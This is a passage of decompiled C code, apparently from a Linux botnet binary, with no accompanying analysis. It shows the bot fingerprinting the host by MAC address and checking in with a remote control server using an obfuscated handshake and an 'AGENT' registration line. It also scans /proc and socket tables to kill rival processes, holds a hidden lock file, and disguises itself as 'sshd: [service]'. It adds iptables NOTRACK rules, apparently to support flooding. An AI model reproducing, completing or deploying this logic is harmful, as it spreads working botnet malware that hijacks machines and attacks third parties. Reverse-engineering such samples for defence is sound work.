                       (ushort)(SUB161(auVar27 >> 0x57,0) & 1) << 10 |
                       (ushort)(SUB161(auVar27 >> 0x5f,0) & 1) << 0xb |
                       (ushort)(SUB161(auVar27 >> 0x67,0) & 1) << 0xc |
                       (ushort)(SUB161(auVar27 >> 0x6f,0) & 1) << 0xd |
                       (ushort)(SUB161(auVar27 >> 0x77,0) & 1) << 0xe |
                      (ushort)(byte)(auVar27[0xf] >> 7) << 0xf) != 0xffff) goto LAB_010069a5;
        }
      }
    }
    lVar10 = FUN_0100d356("/sys/class/net");
    if (lVar10 != 0) {
      local_548._8_8_ = 0x303a30303a30303a;
      local_548._0_8_ = 0x30303a30303a3030;
      do {
        do {
          do {
            do {
              do {
                do {
                  lVar8 = FUN_0100d39e(lVar10);
                  if (lVar8 == 0) goto LAB_01006b06;
                } while (*(char *)(lVar8 + 0x13) == '.');
                iVar3 = FUN_01015b10(lVar8 + 0x13,&DAT_01000696);
              } while (iVar3 == 0);
              FUN_01012d14(&local_238,0x200,"/sys/class/net/%s/address",lVar8 + 0x13);
              iVar3 = FUN_0100dc56(&local_238,0);
            } while (iVar3 < 0);
            uVar4 = FUN_01017ff9(iVar3,local_668,0x3f);
            FUN_01017e5f(iVar3);
          } while ((int)uVar4 < 1);
          local_668[uVar4] = 0;
          puVar6 = (undefined1 *)FUN_01015930(local_668,10);
          if (puVar6 != (undefined1 *)0x0) {
            *puVar6 = 0;
          }
          uVar7 = FUN_01015b50(local_668);
        } while (uVar7 < 0xb);
        auVar22[0] = -(local_658[0] == DAT_01000250);
        auVar22[1] = -(local_658[1] == UNK_01000251);
        auVar22[2] = -(UNK_01000252 == '\0');
        auVar22[3] = -(UNK_01000253 == '\0');
        auVar22[4] = -(UNK_01000254 == '\0');
        auVar22[5] = -(UNK_01000255 == '\0');
        auVar22[6] = -(UNK_01000256 == '\0');
        auVar22[7] = -(UNK_01000257 == '\0');
        auVar22[8] = -(UNK_01000258 == '\0');
        auVar22[9] = -(UNK_01000259 == '\0');
        auVar22[10] = -(UNK_0100025a == '\0');
        auVar22[0xb] = -(UNK_0100025b == '\0');
        auVar22[0xc] = -(UNK_0100025c == '\0');
        auVar22[0xd] = -(UNK_0100025d == '\0');
        auVar22[0xe] = -(UNK_0100025e == '\0');
        auVar22[0xf] = -(UNK_0100025f == '\0');
        auVar28[0] = -(local_668[0] == local_548[0]);
        auVar28[1] = -(local_668[1] == local_548[1]);
        auVar28[2] = -(local_668[2] == local_548[2]);
        auVar28[3] = -(local_668[3] == local_548[3]);
        auVar28[4] = -(local_668[4] == local_548[4]);
        auVar28[5] = -(local_668[5] == local_548[5]);
        auVar28[6] = -(local_668[6] == local_548[6]);
        auVar28[7] = -(local_668[7] == local_548[7]);
        auVar28[8] = -(local_668[8] == local_548[8]);
        auVar28[9] = -(local_668[9] == local_548[9]);
        auVar28[10] = -(local_668[10] == local_548[10]);
        auVar28[0xb] = -(local_668[0xb] == local_548[0xb]);
        auVar28[0xc] = -(local_668[0xc] == local_548[0xc]);
        auVar28[0xd] = -(local_668[0xd] == local_548[0xd]);
        auVar28[0xe] = -(local_668[0xe] == local_548[0xe]);
        auVar28[0xf] = -(local_668[0xf] == local_548[0xf]);
        auVar28 = auVar28 & auVar22;
      } while ((ushort)((ushort)(SUB161(auVar28 >> 7,0) & 1) |
                        (ushort)(SUB161(auVar28 >> 0xf,0) & 1) << 1 |
                        (ushort)(SUB161(auVar28 >> 0x17,0) & 1) << 2 |
                        (ushort)(SUB161(auVar28 >> 0x1f,0) & 1) << 3 |
                        (ushort)(SUB161(auVar28 >> 0x27,0) & 1) << 4 |
                        (ushort)(SUB161(auVar28 >> 0x2f,0) & 1) << 5 |
                        (ushort)(SUB161(auVar28 >> 0x37,0) & 1) << 6 |
                        (ushort)(SUB161(auVar28 >> 0x3f,0) & 1) << 7 |
                        (ushort)(SUB161(auVar28 >> 0x47,0) & 1) << 8 |
                        (ushort)(SUB161(auVar28 >> 0x4f,0) & 1) << 9 |
                        (ushort)(SUB161(auVar28 >> 0x57,0) & 1) << 10 |
                        (ushort)(SUB161(auVar28 >> 0x5f,0) & 1) << 0xb |
                        (ushort)(SUB161(auVar28 >> 0x67,0) & 1) << 0xc |
                        (ushort)(SUB161(auVar28 >> 0x6f,0) & 1) << 0xd |
                        (ushort)(SUB161(auVar28 >> 0x77,0) & 1) << 0xe |
                       (ushort)(byte)(auVar28[0xf] >> 7) << 0xf) == 0xffff);
      FUN_01012d14(local_5e8,0x40,&DAT_0100066d,local_668);
LAB_01006b06:
      FUN_0100d341(lVar10);
    }
  }
  else {
    uVar4 = FUN_01017ff9(iVar3,local_668,0x3f);
    FUN_01017e5f(iVar3);
    if ((int)uVar4 < 1) goto LAB_010066ad;
    local_668[uVar4] = 0;
    puVar6 = (undefined1 *)FUN_01015930(local_668,10);
    if (puVar6 != (undefined1 *)0x0) {
      *puVar6 = 0;
    }
    uVar7 = FUN_01015b50(local_668);
    if (uVar7 < 0xb) goto LAB_010066ad;
    auVar17[0] = -(local_668[0] == '0');
    auVar17[1] = -(local_668[1] == '0');
    auVar17[2] = -(local_668[2] == ':');
    auVar17[3] = -(local_668[3] == '0');
    auVar17[4] = -(local_668[4] == '0');
    auVar17[5] = -(local_668[5] == ':');
    auVar17[6] = -(local_668[6] == '0');
    auVar17[7] = -(local_668[7] == '0');
    auVar17[8] = -(local_668[8] == ':');
    auVar17[9] = -(local_668[9] == '0');
    auVar17[10] = -(local_668[10] == '0');
    auVar17[0xb] = -(local_668[0xb] == ':');
    auVar17[0xc] = -(local_668[0xc] == '0');
    auVar17[0xd] = -(local_668[0xd] == '0');
    auVar17[0xe] = -(local_668[0xe] == ':');
    auVar17[0xf] = -(local_668[0xf] == '0');
    auVar23[0] = -(local_658[0] == DAT_01000250);
    auVar23[1] = -(local_658[1] == UNK_01000251);
    auVar23[2] = -(UNK_01000252 == '\0');
    auVar23[3] = -(UNK_01000253 == '\0');
    auVar23[4] = -(UNK_01000254 == '\0');
    auVar23[5] = -(UNK_01000255 == '\0');
    auVar23[6] = -(UNK_01000256 == '\0');
    auVar23[7] = -(UNK_01000257 == '\0');
    auVar23[8] = -(UNK_01000258 == '\0');
    auVar23[9] = -(UNK_01000259 == '\0');
    auVar23[10] = -(UNK_0100025a == '\0');
    auVar23[0xb] = -(UNK_0100025b == '\0');
    auVar23[0xc] = -(UNK_0100025c == '\0');
    auVar23[0xd] = -(UNK_0100025d == '\0');
    auVar23[0xe] = -(UNK_0100025e == '\0');
    auVar23[0xf] = -(UNK_0100025f == '\0');
    auVar23 = auVar23 & auVar17;
    if ((ushort)((ushort)(SUB161(auVar23 >> 7,0) & 1) | (ushort)(SUB161(auVar23 >> 0xf,0) & 1) << 1
                 | (ushort)(SUB161(auVar23 >> 0x17,0) & 1) << 2 |
                 (ushort)(SUB161(auVar23 >> 0x1f,0) & 1) << 3 |
                 (ushort)(SUB161(auVar23 >> 0x27,0) & 1) << 4 |
                 (ushort)(SUB161(auVar23 >> 0x2f,0) & 1) << 5 |
                 (ushort)(SUB161(auVar23 >> 0x37,0) & 1) << 6 |
                 (ushort)(SUB161(auVar23 >> 0x3f,0) & 1) << 7 |
                 (ushort)(SUB161(auVar23 >> 0x47,0) & 1) << 8 |
                 (ushort)(SUB161(auVar23 >> 0x4f,0) & 1) << 9 |
                 (ushort)(SUB161(auVar23 >> 0x57,0) & 1) << 10 |
                 (ushort)(SUB161(auVar23 >> 0x5f,0) & 1) << 0xb |
                 (ushort)(SUB161(auVar23 >> 0x67,0) & 1) << 0xc |
                 (ushort)(SUB161(auVar23 >> 0x6f,0) & 1) << 0xd |
                 (ushort)(SUB161(auVar23 >> 0x77,0) & 1) << 0xe |
                (ushort)(byte)(auVar23[0xf] >> 7) << 0xf) == 0xffff) goto LAB_010066ad;
LAB_010069a5:
    FUN_01012d14(local_5e8,0x40,&DAT_0100066d,local_668);
  }
  if (local_5e8[0] == '\0') {
    if (local_588[0] == '\0') {
      FUN_01012d14(&local_238,0x140,"%s|%s",local_538,s_unknown_0101a180);
      goto joined_r0x01006d6c;
    }
    puVar6 = local_588;
  }
  else {
    puVar6 = local_5e8;
  }
  FUN_01012d14(&local_238,0x140,&DAT_01000661,local_538,puVar6,s_unknown_0101a180);
joined_r0x01006d6c:
  iVar3 = 0x1505;
  if (local_238 != 0) {
    iVar3 = 0x1505;
    pbVar12 = local_237;
    do {
      iVar3 = (uint)local_238 + iVar3 * 0x21;
      local_238 = *pbVar12;
      pbVar12 = pbVar12 + 1;
    } while (local_238 != 0);
  }
  FUN_01012d14(&DAT_0101f1c0,0xa0,"%s-%s-%08x",local_538,s_unknown_0101a180,iVar3);
  DAT_0101b1c0 = 0;
  uVar4 = FUN_01011063(1,0);
  if ((int)uVar4 < 0) {
    return 0xffffffff;
  }
  uVar5 = FUN_0100db87(uVar4,3,0);
  FUN_0100db87(uVar4,4,uVar5 | 0x800);
  uStack_5e0 = 0;
  local_5e8._0_2_ = 2;
  uVar2 = FUN_01010cf1(9999);
  auVar17 = _local_5e8;
  local_5e8._2_2_ = uVar2;
  uStack_5e0 = auVar17._8_8_;
  uStack_5e4 = local_680;
  iVar3 = FUN_01010c55(uVar4,local_5e8);
  if ((-1 < iVar3) || (piVar9 = (int *)FUN_0100db18(), *piVar9 == 0x73)) {
    local_668 = (undefined1  [16])0x0;
    local_658 = (undefined1  [16])0x0;
    local_648 = (undefined1  [16])0x0;
    local_638 = (undefined1  [16])0x0;
    local_628 = (undefined1  [16])0x0;
    local_618 = (undefined1  [16])0x0;
    local_608 = (undefined1  [16])0x0;
    local_5f8 = (undefined1  [16])0x0;
    *(ulong *)(local_668 + (ulong)(uVar4 >> 6) * 8) =
         *(ulong *)(local_668 + (ulong)(uVar4 >> 6) * 8) | 1L << ((byte)uVar4 & 0x3f);
    local_598 = 5;
    local_590 = 0;
    iVar3 = FUN_01011e30(uVar4 + 1,0,local_668,&local_598);
    if (0 < iVar3) {
      local_684 = 0;
      local_66c = 4;
      FUN_01010cba(uVar4,&local_684,&local_66c);
      if (local_684 == 0) {
        uVar7 = 0;
        FUN_0100db87(uVar4,4,uVar5);
        local_670 = 1;
        FUN_01011006(uVar4,6,1,&local_670,4);
        FUN_01011006(uVar4,1,9,&local_670,4);
        local_674 = 0x1e;
        FUN_01011006(uVar4,6,4,&local_674,4);
        local_678 = 10;
        FUN_01011006(uVar4,6,5,&local_678,4);
        local_67c = 3;
        FUN_01011006(uVar4,6,6,&local_67c,4);
        local_5a8 = 5;
        local_5a0 = 0;
        FUN_01011006(uVar4,1,0x15,&local_5a8,0x10);
        do {
          lVar10 = FUN_01010e32(uVar4,"hello\n" + uVar7,6 - uVar7,0x4000);
          if (lVar10 < 1) {
            if ((-1 < lVar10) || (piVar9 = (int *)FUN_0100db18(), *piVar9 != 4)) goto LAB_01006d13;
          }
          else {
            uVar7 = uVar7 + lVar10;
          }
        } while (uVar7 < 6);
        local_448 = (undefined1  [16])0x0;
        local_458 = (undefined1  [16])0x0;
        local_468 = (undefined1  [16])0x0;
        local_478 = (undefined1  [16])0x0;
        local_488 = (undefined1  [16])0x0;
        local_498 = (undefined1  [16])0x0;
        local_4a8 = (undefined1  [16])0x0;
        local_4b8 = (undefined1  [16])0x0;
        local_4c8 = (undefined1  [16])0x0;
        local_4d8 = (undefined1  [16])0x0;
        local_4e8 = (undefined1  [16])0x0;
        local_4f8 = (undefined1  [16])0x0;
        local_508 = (undefined1  [16])0x0;
        local_518 = (undefined1  [16])0x0;
        local_528 = (undefined1  [16])0x0;
        local_538 = (undefined1  [16])0x0;
        iVar3 = 0x2545f491;
        iVar13 = -0x7a143595;
        iVar15 = -0x61c88647;
        puVar16 = &DAT_01000f3b;
        uVar7 = 3;
        lVar10 = 0;
        do {
          iVar15 = iVar15 * 0x19660d + 0x3c6ef35f;
          iVar13 = iVar13 * 0x41c64e6d + 0x3039;
          iVar3 = iVar3 * 0x343fd + 0x269ec3;
          local_588[lVar10] =
               (byte)((uint)iVar3 >> 8) ^
               (byte)((uint)iVar13 >> 0x10) ^ (byte)((uint)iVar15 >> 0x18) ^
               puVar16[(uVar7 / 0xe) * -0xe];
          lVar10 = lVar10 + 1;
          puVar16 = puVar16 + 5;
          uVar7 = uVar7 + 5;
        } while (lVar10 != 0xe);
        local_588[0xe] = 0;
        iVar3 = FUN_0100ced0(uVar4,local_538,0x100);
        if ((0 < iVar3) && (iVar3 = FUN_01015b10(local_538,local_588), iVar3 == 0)) {
          FUN_01012d14(&local_238,0x200,"AGENT %s %s %s\n",&DAT_0101f1c0,s_unknown_0101a180,"7.5Pro"
                      );
          uVar11 = FUN_01015b50(&local_238);
          iVar3 = FUN_0100d0d0(uVar4,&local_238,uVar11);
          if (-1 < iVar3) {
            FUN_010035c4(local_438,0,0x200);
            iVar3 = FUN_0100ced0(uVar4,local_438,0x200);
            if (iVar3 < 1) {
              if (-1 < iVar3) {
                return uVar4;
              }
            }
            else {
              lVar10 = FUN_01015de0(local_438,"REJECT");
              if ((((lVar10 == 0) && (lVar10 = FUN_01015de0(local_438,&DAT_01000b09), lVar10 == 0))
                  && (lVar10 = FUN_01015de0(local_438,&DAT_01000b04), lVar10 == 0)) &&
                 ((lVar10 = FUN_01015de0(local_438,"ERROR"), lVar10 == 0 &&
                  (lVar10 = FUN_01015de0(local_438,&DAT_01000b1f), lVar10 == 0)))) {
                return uVar4;
              }
            }
          }
        }
      }
    }
  }
LAB_01006d13:
  FUN_01017e5f(uVar4);
  return 0xffffffff;
}

// ---- FUN_01007130 @ 01007130 ----

void FUN_01007130(void)

{
  int iVar1;
  uint uVar2;
  long lVar3;
  long lVar4;
  undefined1 *puVar5;
  long lVar6;
  ulong uVar7;
  long lVar8;
  long lVar9;
  long lVar10;
  long lVar11;
  char *pcVar12;
  int iVar13;
  bool bVar14;
  uint local_137c;
  undefined1 local_1378 [64];
  char local_1338 [2];
  undefined2 uStack_1336;
  uint uStack_1334;
  undefined1 local_1330 [504];
  long local_1138 [32];
  char local_1038 [4104];
  
  lVar3 = FUN_01012652("/proc/net/tcp",&DAT_01000670);
  if (lVar3 == 0) {
    local_137c = 0;
  }
  else {
    lVar4 = FUN_0101241b(local_1038,lVar3);
    if (lVar4 == 0) {
      local_137c = 0;
    }
    else {
      local_137c = 0;
      while ((lVar4 = FUN_0101241b(local_1038,lVar3), lVar4 != 0 && ((int)local_137c < 0x20))) {
        FUN_01012d14(local_1338,0x200,&DAT_0100066d,local_1038);
        lVar4 = FUN_010162d0(local_1338,&DAT_01000dbf);
        if (lVar4 != 0) {
          lVar6 = 0;
          iVar13 = 0;
          lVar9 = 0;
          lVar11 = 0;
          do {
            lVar8 = lVar9;
            lVar10 = lVar4;
            if (((iVar13 != 1) && (lVar8 = lVar4, lVar10 = lVar11, iVar13 != 9)) &&
               (lVar8 = lVar9, iVar13 == 3)) {
              lVar6 = lVar4;
            }
            iVar13 = iVar13 + 1;
            lVar4 = FUN_010162d0(0,&DAT_01000dbf);
            lVar9 = lVar8;
            lVar11 = lVar10;
          } while (lVar4 != 0);
          if ((((lVar10 != 0) && (lVar6 != 0)) &&
              ((lVar8 != 0 &&
               ((iVar13 = FUN_01015b10(lVar6,&DAT_01000b60), iVar13 == 0 &&
                (lVar4 = FUN_01015930(lVar10,0x3a), lVar4 != 0)))))) &&
             (lVar4 = FUN_01015580(lVar4 + 1), lVar4 == 0xea65)) {
            lVar4 = FUN_01015054(lVar8);
            lVar6 = (long)(int)local_137c;
            local_137c = local_137c + 1;
            local_1138[lVar6] = lVar4;
          }
        }
      }
    }
    FUN_01012249(lVar3);
  }
  lVar3 = FUN_01012652("/proc/net/tcp6",&DAT_01000670);
  if (lVar3 != 0) {
    lVar4 = FUN_0101241b(local_1038,lVar3);
    if (lVar4 != 0) {
      while ((lVar4 = FUN_0101241b(local_1038,lVar3), lVar4 != 0 && ((int)local_137c < 0x20))) {
        FUN_01012d14(local_1338,0x200,&DAT_0100066d,local_1038);
        lVar4 = FUN_010162d0(local_1338,&DAT_01000dbf);
        if (lVar4 != 0) {
          lVar9 = 0;
          iVar13 = 0;
          lVar6 = 0;
          lVar11 = 0;
          do {
            lVar8 = lVar6;
            lVar10 = lVar4;
            if (((iVar13 != 1) && (lVar8 = lVar4, lVar10 = lVar11, iVar13 != 3)) &&
               (lVar8 = lVar6, iVar13 == 9)) {
              lVar9 = lVar4;
            }
            iVar13 = iVar13 + 1;
            lVar4 = FUN_010162d0(0,&DAT_01000dbf);
            lVar6 = lVar8;
            lVar11 = lVar10;
          } while (lVar4 != 0);
          if ((((lVar10 != 0) && (lVar8 != 0)) &&
              ((lVar9 != 0 &&
               ((iVar13 = FUN_01015b10(lVar8,&DAT_01000b60), iVar13 == 0 &&
                (lVar4 = FUN_01015930(lVar10,0x3a), lVar4 != 0)))))) &&
             (lVar4 = FUN_01015580(lVar4 + 1), lVar4 == 0xea65)) {
            lVar4 = FUN_01015054(lVar9);
            lVar6 = (long)(int)local_137c;
            local_137c = local_137c + 1;
            local_1138[lVar6] = lVar4;
          }
        }
      }
    }
    FUN_01012249(lVar3);
  }
  if ((local_137c != 0) && (lVar3 = FUN_0100d356("/proc"), lVar3 != 0)) {
LAB_01007470:
    while (lVar4 = FUN_0100d39e(lVar3), lVar4 != 0) {
      if ((((*(byte *)(lVar4 + 0x13) - 0x30 < 10) &&
           (iVar13 = FUN_01014ff9(lVar4 + 0x13), 1 < iVar13)) &&
          (iVar1 = FUN_01017fb6(), iVar1 != iVar13)) && (iVar1 = FUN_01017fbe(), iVar1 != iVar13)) {
        FUN_01012d14(local_1378,0x40,"/proc/%d/fd",iVar13);
        lVar4 = FUN_0100d356(local_1378);
        if (lVar4 != 0) {
          bVar14 = false;
          do {
            lVar6 = FUN_0100d39e(lVar4);
            if ((bVar14) || (lVar6 == 0)) goto LAB_0100759c;
            bVar14 = false;
            if (*(char *)(lVar6 + 0x13) != '.') {
              bVar14 = false;
              FUN_01012d14(local_1038,0x200,&DAT_0100066a,local_1378,lVar6 + 0x13);
              lVar6 = FUN_01018027(local_1038,local_1338,0x7f);
              if (((0 < lVar6) &&
                  (local_1338[lVar6] = '\0',
                  CONCAT44(uStack_1334,CONCAT22(uStack_1336,CONCAT11(local_1338[1],local_1338[0])))
                  == 0x5b3a74656b636f73)) && (lVar6 = FUN_01015054(local_1330), 0 < (int)local_137c)
                 ) {
                uVar7 = 0;
                do {
                  if (local_1138[uVar7] == lVar6) {
                    bVar14 = true;
                    break;
                  }
                  uVar7 = uVar7 + 1;
                } while (local_137c != uVar7);
              }
            }
          } while( true );
        }
      }
    }
    FUN_0100d341(lVar3);
  }
  lVar3 = FUN_0100d356("/proc");
  if (lVar3 != 0) {
LAB_01007610:
    lVar4 = FUN_0100d39e(lVar3);
    if (lVar4 != 0) {
      if (((*(byte *)(lVar4 + 0x13) - 0x30 < 10) &&
          (iVar13 = FUN_01014ff9(lVar4 + 0x13), 1 < iVar13)) &&
         ((iVar1 = FUN_01017fb6(), iVar1 != iVar13 && (iVar1 = FUN_01017fbe(), iVar1 != iVar13)))) {
        FUN_01012d14(local_1138,0x40,"/proc/%d/exe",iVar13);
        lVar4 = FUN_01018027(local_1138,local_1038,0xfff);
        if (0 < lVar4) {
          local_1038[lVar4] = '\0';
          lVar4 = FUN_01015da0(local_1038);
          pcVar12 = (char *)(lVar4 + 1);
          if (lVar4 == 0) {
            pcVar12 = local_1038;
          }
          if (*pcVar12 != '\0') {
            iVar1 = FUN_01015d30(pcVar12,&DAT_0100091b,2);
            if ((iVar1 != 0) && (iVar1 = FUN_01015d30(pcVar12,".svc-",5), iVar1 != 0)) {
              lVar4 = -0xb8;
              do {
                iVar1 = FUN_01015b10(pcVar12,*(undefined8 *)
                                              ((long)&PTR_s_bot_ppc64_01001028 + lVar4));
                if (iVar1 == 0) break;
                bVar14 = lVar4 != 0;
                lVar4 = lVar4 + 8;
              } while (bVar14);
              if (iVar1 != 0) goto LAB_0100770f;
            }
            iVar1 = FUN_01017fb6();
            if ((iVar1 != iVar13) && (iVar1 = FUN_01017fbe(), iVar1 != iVar13)) {
              FUN_01011eea(iVar13);
            }
            goto LAB_01007610;
          }
        }
LAB_0100770f:
        FUN_01012d14(local_1138,0x40,"/proc/%d/cmdline",iVar13);
        iVar1 = FUN_0100dc56(local_1138,0);
        if (iVar1 < 0) {
LAB_010077ef:
          FUN_01012d14(local_1138,0x40,"/proc/%d/comm",iVar13);
          iVar1 = FUN_0100dc56(local_1138,0);
          if (iVar1 < 0) goto LAB_01007610;
          uVar2 = FUN_01017ff9(iVar1,local_1338,0x3f);
          FUN_01017e5f(iVar1);
          if ((int)uVar2 < 1) goto LAB_01007610;
          local_1338[uVar2] = '\0';
          puVar5 = (undefined1 *)FUN_01015930(local_1338,10);
          if (puVar5 != (undefined1 *)0x0) {
            *puVar5 = 0;
          }
          if (local_1338[0] == '\0') goto LAB_01007610;
          if ((CONCAT11(local_1338[1],local_1338[0]) != 0x6b2e) &&
             ((uStack_1334 & 0xff) != 0x2d ||
              CONCAT22(uStack_1336,CONCAT11(local_1338[1],local_1338[0])) != 0x6376732e)) {
            lVar4 = -0xb8;
            do {
              iVar1 = FUN_01015b10(local_1338,
                                   *(undefined8 *)((long)&PTR_s_bot_ppc64_01001028 + lVar4));
              if (iVar1 == 0) break;
              bVar14 = lVar4 != 0;
              lVar4 = lVar4 + 8;
            } while (bVar14);
            if (iVar1 != 0) goto LAB_01007610;
          }
        }
        else {
          uVar2 = FUN_01017ff9(iVar1,local_1338,0x1ff);
          FUN_01017e5f(iVar1);
          if ((int)uVar2 < 1) goto LAB_010077ef;
          local_1338[uVar2] = '\0';
          lVar4 = FUN_01015da0(local_1338);
          pcVar12 = (char *)(lVar4 + 1);
          if (lVar4 == 0) {
            pcVar12 = local_1338;
          }
          if (*pcVar12 == '\0') goto LAB_010077ef;
          iVar1 = FUN_01015d30(pcVar12,&DAT_0100091b,2);
          if ((iVar1 != 0) && (iVar1 = FUN_01015d30(pcVar12,".svc-",5), iVar1 != 0)) {
            lVar4 = -0xb8;
            do {
              iVar1 = FUN_01015b10(pcVar12,*(undefined8 *)((long)&PTR_s_bot_ppc64_01001028 + lVar4))
              ;
              if (iVar1 == 0) break;
              bVar14 = lVar4 != 0;
              lVar4 = lVar4 + 8;
            } while (bVar14);
            if (iVar1 != 0) goto LAB_010077ef;
          }
        }
        iVar1 = FUN_01017fb6();
        if ((iVar1 != iVar13) && (iVar1 = FUN_01017fbe(), iVar1 != iVar13)) {
          FUN_01011eea(iVar13);
        }
      }
      goto LAB_01007610;
    }
    FUN_0100d341(lVar3);
  }
  FUN_010180d4(200000);
  return;
LAB_0100759c:
  FUN_0100d341(lVar4);
  if ((bVar14) &&
     ((iVar1 = FUN_01017fb6(), iVar1 != iVar13 && (iVar1 = FUN_01017fbe(), iVar1 != iVar13)))) {
    FUN_01011eea(iVar13);
  }
  goto LAB_01007470;
}

// ---- FUN_01007930 @ 01007930 ----

bool FUN_01007930(void)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  long lVar4;
  char *pcVar5;
  uint uVar6;
  bool bVar7;
  undefined8 local_1098;
  undefined8 uStack_1090;
  undefined8 local_1088;
  undefined8 uStack_1080;
  undefined1 local_1078 [64];
  char local_1038 [4104];
  
  bVar7 = false;
  uVar6 = 0;
  do {
    DAT_0101a1a0 = FUN_0100dc56("/var/run/.stress.lock",0x42,0x180);
    if ((DAT_0101a1a0 < 0) &&
       (DAT_0101a1a0 = FUN_0100dc56("/tmp/.stress.lock",0x42,0x180), DAT_0101a1a0 < 0)) {
      return bVar7;
    }
    iVar1 = FUN_0100dd5d(DAT_0101a1a0);
    if (iVar1 == 0) {
      FUN_01017ee7(DAT_0101a1a0);
      FUN_01017fce(DAT_0101a1a0,0,0);
      uVar3 = FUN_01017fb6();
      iVar1 = FUN_01012d14(local_1038,0x20,&DAT_01000d4e,uVar3);
      if (iVar1 < 1) {
        return bVar7;
      }
      FUN_01018126(DAT_0101a1a0,local_1038,iVar1);
      return bVar7;
    }
    local_1088 = 0;
    uStack_1080 = 0;
    local_1098 = 0;
    uStack_1090 = 0;
    FUN_01017fce(DAT_0101a1a0,0,0);
    lVar4 = FUN_01017ff9(DAT_0101a1a0,&local_1098,0x1f);
    if (((0 < lVar4) && (iVar1 = FUN_01014ff9(&local_1098), 1 < iVar1)) &&
       (iVar2 = FUN_01017fb6(), iVar1 != iVar2)) {
      FUN_01012d14(local_1078,0x40,"/proc/%d/exe",iVar1);
      lVar4 = FUN_01018027(local_1078,local_1038,0xfff);
      if (0 < lVar4) {
        local_1038[lVar4] = '\0';
        lVar4 = FUN_01015da0(local_1038);
        pcVar5 = (char *)(lVar4 + 1);
        if (lVar4 == 0) {
          pcVar5 = local_1038;
        }
        if (*pcVar5 == '\0') {
LAB_01007956:
          lVar4 = FUN_01015de0(pcVar5,".svc-");
          if (lVar4 == 0) goto LAB_01007970;
        }
        else {
          iVar2 = FUN_01015d30(pcVar5,&DAT_0100091b,2);
          if ((iVar2 != 0) && (iVar2 = FUN_01015d30(pcVar5,".svc-",5), iVar2 != 0)) {
            lVar4 = -0xb8;
            do {
              iVar2 = FUN_01015b10(pcVar5,*(undefined8 *)((long)&PTR_s_bot_ppc64_01001028 + lVar4));
              if (iVar2 == 0) break;
              bVar7 = lVar4 != 0;
              lVar4 = lVar4 + 8;
            } while (bVar7);
            if (iVar2 != 0) goto LAB_01007956;
          }
        }
        FUN_01011eea(iVar1);
      }
    }
LAB_01007970:
    FUN_01017e5f(DAT_0101a1a0);
    DAT_0101a1a0 = 0xffffffff;
    FUN_010180d4(100000);
    bVar7 = 4 < uVar6;
    uVar6 = uVar6 + 1;
    if (uVar6 == 6) {
      return bVar7;
    }
  } while( true );
}

// ---- FUN_01007c30 @ 01007c30 ----

undefined8 FUN_01007c30(long *param_1)

{
  long lVar1;
  undefined8 *puVar2;
  code *pcVar3;
  int iVar4;
  uint uVar5;
  ulong uVar6;
  undefined8 uVar7;
  undefined1 local_1c [4];
  
  iVar4 = FUN_010113ab();
  if (iVar4 < 0) {
    uVar7 = 0xffffffff;
  }
  else {
    if (iVar4 != 0) {
      FUN_01017e0a(0);
      pcVar3 = (code *)swi(3);
      uVar7 = (*pcVar3)();
      return uVar7;
    }
    FUN_0101805b();
    FUN_01012229();
    FUN_01017e3a(&DAT_01000c53);
    uVar5 = FUN_0100dc56("/dev/null",2);
    if (-1 < (int)uVar5) {
      FUN_01017ec1(uVar5,0);
      FUN_01017ec1(uVar5,1);
      FUN_01017ec1(uVar5,2);
      if (2 < uVar5) {
        FUN_01017e5f(uVar5);
      }
    }
    FUN_0100dd89(0xf,"sshd: [service]");
    FUN_01012114(1,1);
    FUN_01012114(2,FUN_0100ceb0);
    FUN_01012114(0xf,FUN_0100ceb0);
    iVar4 = FUN_010113ab();
    while (iVar4 != 0) {
      while (-1 < iVar4) {
        DAT_0101f260 = iVar4;
        FUN_01011dc5(iVar4,local_1c);
        DAT_0101f260 = 0;
        FUN_01018079(1);
        iVar4 = FUN_010113ab();
        if (iVar4 == 0) goto LAB_01007d42;
      }
      FUN_01018079(3);
      iVar4 = FUN_010113ab();
    }
LAB_01007d42:
    DAT_0101f260 = 0;
    uVar7 = 0;
    FUN_0100dd89(0xf,&DAT_01000aa6);
    if (((param_1 != (long *)0x0) && (lVar1 = *param_1, lVar1 != 0)) &&
       (uVar6 = FUN_01015b50(lVar1), 0xb < uVar6)) {
      FUN_010035c4(lVar1,0,uVar6);
      puVar2 = (undefined8 *)*param_1;
      *puVar2 = 0x635b203a64687373;
      *(undefined8 *)((long)puVar2 + 5) = 0x5d65726f635b20;
    }
    FUN_01012114(2,FUN_01007e10);
    FUN_01012114(0xf,FUN_01007e10);
    FUN_01012114(0xd,1);
    FUN_01012114(1,1);
    FUN_01012114(0x11,1);
  }
  return uVar7;
}

// ---- FUN_01008070 @ 01008070 ----
void FUN_01008070(void)

{
  long lVar1;
  undefined1 auStack_c8 [192];
  
  FUN_01017355(&DAT_0102f3d0);
  if (DAT_0101f380 != 0) {
    _DAT_0101f384 = 1;
    DAT_0101f380 = 0;
    FUN_01017719(&DAT_0102f3d0);
    if (0 < DAT_010293c0) {
      lVar1 = 0;
      do {
        FUN_010171aa((&DAT_0102e3d0)[lVar1],0);
        lVar1 = lVar1 + 1;
      } while (lVar1 < DAT_010293c0);
    }
    DAT_0101a1a4 = 1;
    if (DAT_010293c4 != 0) {
      FUN_01012d14(auStack_c8,0xc0,
                   "iptables -t raw -D OUTPUT -m mark --mark 0x%x -j NOTRACK 2>/dev/null");
      FUN_010084c0(auStack_c8);
      DAT_010293c4 = 0;
    }
    FUN_01017355(&DAT_0102f3d0);
    DAT_010293c0 = 0;
    _DAT_0101f384 = 0;
    DAT_0101f380 = 0;
    DAT_0101f388 = 0;
    FUN_01017719(&DAT_0102f3d0);
    return;
  }
  FUN_01017719(&DAT_0102f3d0);
  return;
}

// ---- FUN_010084c0 @ 010084c0 ----

void FUN_010084c0(char *param_1)

{
  char cVar1;
  byte bVar2;
  code *pcVar3;
  int iVar4;
  uint uVar5;
  undefined1 *puVar6;
  undefined1 *puVar7;
  char *pcVar8;
  char *pcVar9;
  ulong uVar10;
  bool bVar11;
  undefined1 local_1028 [4104];
  
  iVar4 = FUN_010113ab();
  if (iVar4 == 0) {
    FUN_0101805b();
    uVar5 = FUN_0100dc56("/dev/null",2);
    pcVar8 = param_1;
    if (-1 < (int)uVar5) {
      FUN_01017ec1(uVar5,0);
      FUN_01017ec1(uVar5,1);
      FUN_01017ec1(uVar5,2);
      if (2 < uVar5) {
        FUN_01017e5f(uVar5);
      }
    }
